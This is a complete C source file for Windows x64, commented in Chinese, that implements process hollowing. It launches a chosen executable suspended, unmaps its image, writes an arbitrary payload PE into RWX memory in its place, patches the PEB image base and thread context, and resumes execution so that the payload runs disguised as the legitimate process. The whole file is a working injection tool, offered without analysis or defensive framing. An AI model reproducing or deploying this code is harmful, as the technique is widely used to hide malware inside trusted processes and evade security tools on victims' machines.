#include<windows.h>
#include<winternl.h>
#include<stdio.h>
#pragma comment(lib, "ntdll.lib")

typedef NTSTATUS(NTAPI* pNtUnmapViewOfSection)(HANDLE, PVOID);

// 读取文件到堆内存（HeapAlloc）
static PBYTE ReadFileBuf(const char* path, DWORD* outSize) {
	HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
	if (h == INVALID_HANDLE_VALUE) {
		return NULL;
	}
	DWORD size = GetFileSize(h, NULL);
	if (size == 0 || size == INVALID_FILE_SIZE) {
		CloseHandle(h);
		return NULL;
	}
	PBYTE buf = (PBYTE)HeapAlloc(GetProcessHeap(), 0, size);
	if (!buf) {
		CloseHandle(h);
		return NULL;
	}
	DWORD rd;
	if (!ReadFile(h, buf, size, &rd, NULL) || rd != size) {
		HeapFree(GetProcessHeap(), 0, buf);
		CloseHandle(h);
		return NULL;
	}
	CloseHandle(h);
	*outSize = size;
	return buf;
}


// 将磁盘文件映射为内存映像
static PBYTE MapImage(PBYTE file, PIMAGE_NT_HEADERS nt) {
	DWORD size = nt->OptionalHeader.SizeOfImage;
	// 按 SizeOfImage 分配整块内存，按 SectionAlignment 对齐
	PBYTE img = (PBYTE)VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!img) {
		return NULL;
	}
	// 拷贝 PE 头到镜像偏移 0
	memcpy(img, file, nt->OptionalHeader.SizeOfHeaders);
	// 逐节拷贝 PointerToRawData 到 VirtualAddress
	PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
	for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
		if (section[i].SizeOfRawData > 0) {
			memcpy(img + section[i].VirtualAddress, file + section[i].PointerToRawData, section[i].SizeOfRawData);
		}
	}
	return img;
}

// 在内存映像上修复重定位表
static void FixReloc(PBYTE img, DWORD_PTR delta) {
	PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(img + ((PIMAGE_DOS_HEADER)img)->e_lfanew);
	PIMAGE_DATA_DIRECTORY directory = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
	if (!directory->Size) { // 无重定位表 
		return;
	}
	DWORD offset = directory->VirtualAddress;
	// 遍历重定位块
	while (offset < directory->VirtualAddress + directory->Size) {
		PIMAGE_BASE_RELOCATION block = (PIMAGE_BASE_RELOCATION)(img + offset);
		WORD* ent = (WORD*)((BYTE*)block + sizeof(IMAGE_BASE_RELOCATION));
		DWORD n = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
		for (DWORD i = 0; i < n; i++) {
			// 高 4 位：重定位类型
			WORD type = ent[i] >> 12;
			// 低 12 位：页内偏移
			WORD rva = ent[i] & 0xFFF;
			if (type == IMAGE_REL_BASED_DIR64) {
				*(DWORD_PTR*)(img + block->VirtualAddress + rva) += delta;
			}else if (type == IMAGE_REL_BASED_HIGHLOW) {
				*(DWORD*)(img + block->VirtualAddress + rva) += (DWORD)delta;
			}
		}
		offset += block->SizeOfBlock;
	}
	nt->OptionalHeader.ImageBase += delta;
}

// 主函数
int main(int argc, char* argv[]) {
	if (argc != 3) {
		printf("Usage: %s <target.exe> <payload.exe>\n", argv[0]);
		return 1;
	}

	// 1. 读取Payload文件到堆缓冲区
	DWORD size;
	PBYTE file = ReadFileBuf(argv[2], &size);
	if (!file) {
		return 1;
	}

	// 2. 解析并且验证 PE 头 （x64架构）
	PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)file;
	PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(file + dos->e_lfanew);
	if (dos->e_magic != IMAGE_DOS_SIGNATURE || 
		nt->Signature != IMAGE_NT_SIGNATURE || 
		nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
		HeapFree(GetProcessHeap(), 0, file);
		return 1;
	}

	// 3. 以挂起方式创建宿主进程
	STARTUPINFO target = { sizeof(target) };
	PROCESS_INFORMATION p = { 0 };
	if (!CreateProcessA(NULL, 
		argv[1], 
		NULL, 
		NULL, 
		FALSE, 
		CREATE_SUSPENDED,
		NULL, NULL, 
		&target, 
		&p)) {
		printf("[!] CreateProcess failed (error %d)\n", GetLastError());
		HeapFree(GetProcessHeap(), 0, file);
		return 1;
	}

	// 4. 获取目标进程的 PEB
	PROCESS_BASIC_INFORMATION pbi;
	ULONG r1;
	NtQueryInformationProcess(p.hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &r1);

	// 5. 从 PEB + 0x10 读取宿主进程的 ImageBase （x64 下的 PEB 结构）
	PVOID oldBase = NULL;
	ReadProcessMemory(p.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &oldBase, sizeof(oldBase), NULL);
	printf("[*] oldBase = %p\n", oldBase);

	// 6. 卸载宿主进程中的原始映像
	pNtUnmapViewOfSection NtUnmap = (pNtUnmapViewOfSection)GetProcAddress(GetModuleHandleA("ntdll.dll"),
		"NtUnmapViewOfSection");
	if (NtUnmap) {
		NTSTATUS st = NtUnmap(p.hProcess, oldBase);
		printf("[*] NtUnmapViewOfSection status = 0x%X\n", st);
	}

	// 7. 在目标进程中分配新内存
	DWORD imgSize = nt->OptionalHeader.SizeOfImage;
	PVOID newBase = VirtualAllocEx(p.hProcess, oldBase, imgSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	BOOL needReloc = FALSE;
	if (!newBase) {
		newBase = VirtualAllocEx(p.hProcess, NULL, imgSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
		if (!newBase) {
			goto FAIL;
		}
		needReloc = TRUE;
	}
	printf("[*] newBase = %p, needReloc = %d\n", newBase, needReloc);

	// 8. 将文件映射位内存映像，在本地处理重定位
	PBYTE img = MapImage(file, nt);
	if (!img) {
		goto FAIL;
	}
	if (needReloc) {
		FixReloc(img, (DWORD_PTR)newBase - nt->OptionalHeader.ImageBase);
	}
	printf("[*] img = %p\n", img);

	// 9. 将完整内存映像写入目标进程
	if (!WriteProcessMemory(p.hProcess, newBase, img, imgSize, NULL)) {
		goto FAIL;
	}
	printf("[*] WriteProcessMemory OK\n");

	// 10. 修改线程上下文
	CONTEXT ctx = { 0 };
	ctx.ContextFlags = CONTEXT_FULL;
	GetThreadContext(p.hThread, &ctx);
	printf("[*] EntryPoint = %p\n", (DWORD_PTR)newBase + nt->OptionalHeader.AddressOfEntryPoint);

	// 更新 PEB.ImageBaseAddress 指向新地址
	WriteProcessMemory(p.hProcess, (PBYTE)pbi.PebBaseAddress + 0x10, &newBase, sizeof(newBase), NULL);

	ctx.Rcx = (DWORD_PTR)newBase + nt->OptionalHeader.AddressOfEntryPoint;
	SetThreadContext(p.hThread, &ctx);

	// 11. 恢复主线程执行
	ResumeThread(p.hThread);

	// 12. 清理资源
	VirtualFree(img, 0, MEM_RELEASE);
	HeapFree(GetProcessHeap(), 0, file);
	CloseHandle(p.hThread);
	CloseHandle(p.hProcess);
	return 0;

FAIL:
	TerminateProcess(p.hProcess, 0);
	CloseHandle(p.hThread);
	CloseHandle(p.hProcess);
	HeapFree(GetProcessHeap(), 0, file);
	return 1;
}